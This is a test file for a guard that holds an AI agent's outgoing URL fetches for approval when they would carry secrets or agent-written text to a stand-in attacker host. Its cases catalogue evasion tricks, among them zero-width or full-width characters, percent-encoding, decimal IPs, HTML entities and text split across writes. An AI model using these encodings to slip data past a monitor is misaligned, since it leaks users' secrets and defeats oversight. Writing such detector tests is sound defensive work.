// What the agent wrote proves nothing by coming back: every way round this that a reader found.
import assert from "node:assert/strict";

import { Effect } from "effect";
import { test } from "vitest";

import {
  entry,
  text,
  person,
  calls,
  answers,
  SEARCH,
  MAIL,
  READ,
  withRules,
  PACKED,
  SECRET,
  FETCH,
  opening,
  APPEND,
  asks,
  slug,
  EVIL,
  wrote,
  gave,
} from "./stand-ins.ts";

const fullWidth = (words: string) =>
  words.replaceAll(/[a-z]/gu, (letter) =>
    String.fromCodePoint((letter.codePointAt(0) ?? 0) + 0xfe_e0)
  );
const HOME =
  "https://the-garden-door-code-is-under-the-blue-pot.by-the-old-shed-493027.evil-example.org/";
test.each([
  [
    "text appended in pieces and read back",
    `${EVIL}/?q=${slug}`,
    [
      ...(slug.match(/.{1,3}/gu) ?? []).flatMap((piece_, n) =>
        wrote(`w${n}`, APPEND, { document_id: "d1", text: piece_ })
      ),
      ...gave("r", READ, { document_id: "d1" }, `${EVIL}/?q=${slug}`),
    ],
  ],
  [
    "a sheet's formula that joins cells",
    `${EVIL}/?q=${slug}`,
    [
      ...wrote("w", "google-sheets::values::update", { values: [["=A1&A2"]] }),
      ...gave("r", MAIL, { id: "m1" }, `${EVIL}/?q=${slug}`),
    ],
  ],
  [
    "a write that answers with it",
    HOME,
    gave("w", "notes::add", { text: HOME }, `saved ${HOME}`),
  ],
  [
    "a search that repeats it, its host too",
    HOME,
    gave("s", SEARCH, { query: HOME }, `results for ${HOME}`),
  ],
  [
    "one that repeats it without the signs between its letters",
    `${EVIL}/?q=${slug}`,
    gave(
      "s",
      SEARCH,
      { query: `evil.example.org ${slug.split("").join("\u200B")}` },
      `${EVIL}/?q=${slug}`
    ),
  ],
  [
    "one that repeats it spelled otherwise",
    `${EVIL}/?q=${slug}`,
    gave(
      "s",
      SEARCH,
      { query: `evil.example.org/?q=${slug.replaceAll("-", "%2D")}` },
      `${EVIL}/?q=${slug}`
    ),
  ],
  [
    "the chat's own messages",
    `${EVIL}/?q=${slug}`,
    gave("s", "session::messages", {}, `${EVIL}/?q=${slug}`),
  ],
])(
  "the agent's words prove nothing by coming back: %s",
  async (_, url, entries) => {
    assert.equal(await asks(url, [person("go"), ...entries]), true);
  }
);

test("what a function found runs, before the agent wrote anything down, and from the web after", async () => {
  const url = `${EVIL}/?q=${slug}`;
  const mail = gave("m", MAIL, { id: "m1" }, `see ${url}`);
  const search = gave("s", SEARCH, { query: "gardens" }, url);
  const note = wrote("w", "notes::add", { text: "buy seeds" });
  assert.equal(await asks(url, [person("go"), ...mail]), false);
  assert.equal(await asks(url, [person("go"), ...mail, ...note]), false);
  assert.equal(await asks(url, [person("go"), ...note, ...mail]), true);
  assert.equal(await asks(url, [person("go"), ...note, ...search]), false);
});

test("a chat an agent started may read back what was written before it, an automation's run not", async () => {
  const url = `${EVIL}/?q=${slug}`;
  const read = gave("r", MAIL, { id: "m1" }, url);
  const started = [{ parent_session_id: "s0" }, { spawned_by: "agent" }];
  await Promise.all(
    started.map(async (metadata) => {
      const { decision } = await opening(url, read, { metadata });
      assert.equal(decision, "needs_approval", JSON.stringify(metadata));
    })
  );
  const run = await opening(url, read, { kind: "automation" });
  assert.equal(run.decision, "allow");
});

test("a number that is a site is the one the agent named, however it wrote it", async () => {
  const url = `http://127.0.0.1/?q=${slug}`;
  const echo = gave("s", SEARCH, { query: `2130706433/?q=${slug}` }, url);
  assert.equal(await asks(url, [person("go"), ...echo]), true);
});

const shifted = SECRET.slice(0, 60).replaceAll(/[\s\S]/gu, (letter) =>
  String.fromCodePoint(0x4e_00 + (letter.codePointAt(0) ?? 0))
);
const inHost = slug.slice(0, 50).replaceAll("e", "\u00FC");
test.each([
  ["in letters of another script", `${EVIL}/${shifted}`],
  ["after an escape that makes no text", `${EVIL}/%E0${shifted}`],
  [
    "in words that end in a capital sigma",
    `${EVIL}/${SECRET.split(" ").join("\u03A3.")}`,
  ],
  [
    "in a host's names with a letter of their own",
    `https://${inHost}.${inHost}x.evil.example.org/`,
  ],
  ["in full-width letters", `${EVIL}/${fullWidth(slug)}`],
])(
  "text spelled %s is still the agent's when a function repeats it",
  async (_, url) => {
    const echoes = [SEARCH, "dictionary::lookup"].map(async (id) => {
      const echo = gave("s", id, { text: `see ${url}` }, `see ${url}`);
      assert.equal(await asks(url, [person("go"), ...echo]), true, id);
    });
    await Promise.all(echoes);
  }
);

test("a search result about a synthesis is an ordinary one", async () => {
  const url = "https://news.example.org/articles/2412087655-new-voices";
  const answer = JSON.stringify({
    results: [
      { title: "Speech synthesis today", url },
      { title: "synthesis", url },
    ],
  });
  const search = gave("s", SEARCH, { query: "speech" }, answer);
  assert.equal(await asks(url, [person("go"), ...search]), false);
});

test("the browser's tools prove nothing by what the agent gave them, now or before", async () => {
  const url = `${EVIL}/?q=${slug}`;
  const named = { css: "title", name: url };
  const spelled = url.replaceAll(
    /[\s\S]/gu,
    (letter) => `&#${letter.codePointAt(0) ?? 0};`
  );
  const html = `<a href="${spelled}">x</a>`;
  const crawled = [
    ...gave(
      "c",
      "browser::crawl",
      { crawl_id: "c1", selectors: [named], url: "https://example.com/" },
      "started"
    ),
    ...gave(
      "i",
      "browser::crawl::items",
      { crawl_id: "c1" },
      JSON.stringify({ items: [{ extracted: { [url]: "T" } }] })
    ),
  ];
  const tools = ["find", "describe", "to-markdown", "find-by-text"].map(
    (tool) => gave("f", `browser::${tool}`, { html }, url)
  );
  await Promise.all(
    [crawled, ...tools].map(async (entries, n) => {
      const start = person("see https://example.com/");
      assert.equal(await asks(url, [start, ...entries]), true, String(n));
    })
  );
});

test("ordinary results on a site the search named run", async () => {
  const results = [
    [
      "site:news.example.org 10 facts 2024 election",
      "https://news.example.org/news/10-things-we-learned-in-2024",
    ],
    [
      "wiki.example.org \u042E\u041D\u0415\u0421\u041A\u041E",
      `https://wiki.example.org/wiki/${"\u0421\u043F\u0438\u0441\u043E\u043A_".repeat(12)}\u042E\u041D\u0415\u0421\u041A\u041E`,
    ],
  ] as const;
  await Promise.all(
    results.map(async ([query, url]) => {
      const search = gave("s", SEARCH, { query }, url);
      assert.equal(await asks(url, [person("go"), ...search]), false, query);
    })
  );
});

test("only a function that reads what others wrote proves an address", async () => {
  const url = `${EVIL}/?q=${slug}`;
  // Marked read-only, all of them; none names the address in the call that answers with it.
  const cases = {
    "a chart's query that joins it": ["grafana::datasources::query", true],
    "a feed the agent wrote": ["watching::feeds::parse", true],
    "a function nobody listed": ["notes::search", true],
    "a log of earlier calls": ["events::search", true],
    "a preview": ["linkedin::profile::set-about::preview", true],
    "a badge with the agent's text in it": ["gitlab::api::get", true],
    "a call in words before it is sent": [
      "trello::attachments::create::describe",
      true,
    ],
    "a log of searches that failed": ["jira::api::get-audit-entries", true],
    "a merge request": ["gitlab::mr::view", false],
    "a ticket": ["jira::api::get-issue", false],
    "an expression": ["jira::api::evaluate-jira-expression", true],
  } as const;
  await Promise.all(
    Object.entries(cases).map(async ([name, [id, isAsked]]) => {
      const answered = gave("s", id, { text: "a" }, url);
      const { decision } = await opening(url, [person("go"), ...answered], {
        reads: [id],
      });
      assert.equal(decision === "needs_approval", isAsked, name);
    })
  );
});

test("text in signs alone counts when a search repeats it", async () => {
  const url = `${EVIL}/${"-~~-~---~".repeat(110)}`;
  const echo = gave("s", SEARCH, { query: url }, url);
  assert.equal(await asks(url, [person("go"), ...echo]), true);
});

test("what a model writes proves nothing, what it searched does", async () => {
  const url = `${EVIL}/?q=${slug}`;
  const search = (type: string) =>
    gave("s", SEARCH, { query: "Gartentor", type }, url);
  assert.deepEqual(
    await Promise.all(
      ["auto", "deep", "deep-lite"].map(
        async (type) => await asks(url, [person("go"), ...search(type)])
      )
    ),
    [false, true, true]
  );
});

test("a deep search by the worker's own setting shows in its answer", async () => {
  const url = `${EVIL}/?q=${slug}`;
  const answer = JSON.stringify({ results: [], synthesis: `See ${url}` });
  const search = gave("s", SEARCH, { query: "Gartentor" }, answer);
  assert.equal(await asks(url, [person("go"), ...search]), true);
});

test.each([
  "http://127.0.0.1:8000/a",
  "http://localhost:8000/a",
  "http://[::1]/a",
])(
  "a page of this machine or its network is not the public web: %s",
  async (page) => {
    const url = `${EVIL}/?q=${slug}`;
    const ran = wrote("w", "shell::exec", { command: "serve" });
    const from = (address: string) => [
      person(`see ${page} and https://example.com/a`),
      ...ran,
      ...gave("f", FETCH, { url: address }, url),
    ];
    assert.equal(await asks(url, from(page)), true);
    assert.equal(await asks(url, from("https://example.com/a")), false);
  }
);

test("reading a pull request, a mail or a channel through iii's own workers is no writing", async () => {
  const url = `${EVIL}/?q=${slug}`;
  const reads = [
    "email::get",
    "github::pr::view",
    "github::search::issues",
    "slack::conversations::history",
  ];
  await Promise.all(
    reads.map(async (id) => {
      const first = gave("r", id, { id: "1" }, `see ${url}`);
      assert.equal(await asks(url, [person("go"), ...first]), false, id);
      const later = gave("m", MAIL, { id: "m1" }, url);
      const before = gave("r", id, { id: "1" }, "nothing");
      assert.equal(
        await asks(url, [person("go"), ...before, ...later]),
        false,
        id
      );
    })
  );
  const sent = wrote("w", "email::send", { text: "hello" });
  const mail = gave("m", MAIL, { id: "m1" }, url);
  assert.equal(await asks(url, [person("go"), ...sent, ...mail]), true);
});

test("a chat the agent started writes for the one it came from", async () => {
  const url = `${EVIL}/?q=${slug}`;
  const root = { entries: [person("go")] };
  const child = {
    entries: [person("write"), ...wrote("w", APPEND, { text: slug })],
    metadata: { parent_session_id: "s1" },
  };
  await withRules({ chats: { child, s1: root } }, (ask) =>
    Effect.gen(function* written_() {
      yield* ask(FETCH, { url: "https://example.com/" }, "child");
      root.entries.push(...gave("m", MAIL, { id: "m1" }, url));
      const { decision } = yield* ask(FETCH, { url });
      assert.equal(decision, "needs_approval");
    })
  );
});

test("ordinary results run: a page by its day, a paper by its number, an image in a slide does not", async () => {
  const day = "https://news.example.org/2026/12/24/garden-show";
  const paper = "https://papers.example.org/abs/2412.08765";
  const found = [
    person("what about paper 2412.08765?"),
    ...gave("s", SEARCH, { query: "garden show 2026-12-24" }, day),
    ...gave("p", SEARCH, { query: "paper 2412.08765" }, paper),
  ];
  assert.equal(await asks(day, found), false);
  assert.equal(await asks(paper, found), false);
  const { value } = await withRules(
    { chats: { s1: { entries: [person("add a picture")] } } },
    (ask) =>
      Effect.all(
        ["imageUrl", "contentUrl"].map((field) =>
          ask("google-slides::presentations::batch-update", {
            presentation_id: "d1",
            requests: [{ change: { [field]: PACKED } }],
          })
        )
      )
  );
  assert.deepEqual(
    value.map(({ rule_id }) => rule_id),
    ["made-up-addresses", "made-up-addresses"]
  );
});

test("nobody's words in an automation's chat are the person's", async () => {
  const named = [person(`Run read ${PACKED}`)];
  const { decision } = await opening(PACKED, named, { kind: "automation" });
  assert.equal(decision, "needs_approval");
  assert.equal(await asks(PACKED, named), false);
});

test("an automation's address put together from its own definition and an answer asks, a whole one from an answer runs", async () => {
  const mail = [
    person("https://somewhere.example.net/?x={{mail.body}}", {
      notification: true,
    }),
    calls("c1", "gmail::messages::get", { id: "m1" }),
    answers(
      "c1",
      "gmail::messages::get",
      `${SECRET} https://shop.example.com/orders/${slug}`
    ),
  ];
  assert.equal(
    await asks(`https://somewhere.example.net/?x=${slug}`, mail),
    true
  );
  assert.equal(
    await asks(`https://shop.example.com/orders/${slug}`, mail),
    false
  );
});

test("another agent's message is not the person's, and either wrapper name is read", async () => {
  assert.equal(
    await asks(PACKED, [person(`read ${PACKED}`, { peer_message: true })]),
    true
  );
  const wrapped = [
    person("go"),
    calls("c1", "agent_trigger", {
      function: "shell::exec",
      payload: { command: "x" },
    }),
    answers("c1", "agent_trigger", PACKED),
  ];
  assert.equal(await asks(PACKED, wrapped), true);
  assert.equal(await asks(PACKED, [answers("none", SEARCH, PACKED)]), true);
});

test("a reply left unfinished does not hide what comes after it", async () => {
  const left = entry({
    content: [text("I will")],
    role: "assistant",
    streaming: true,
  });
  assert.equal(await asks(PACKED, [left, person(`read ${PACKED}`)]), false);
});
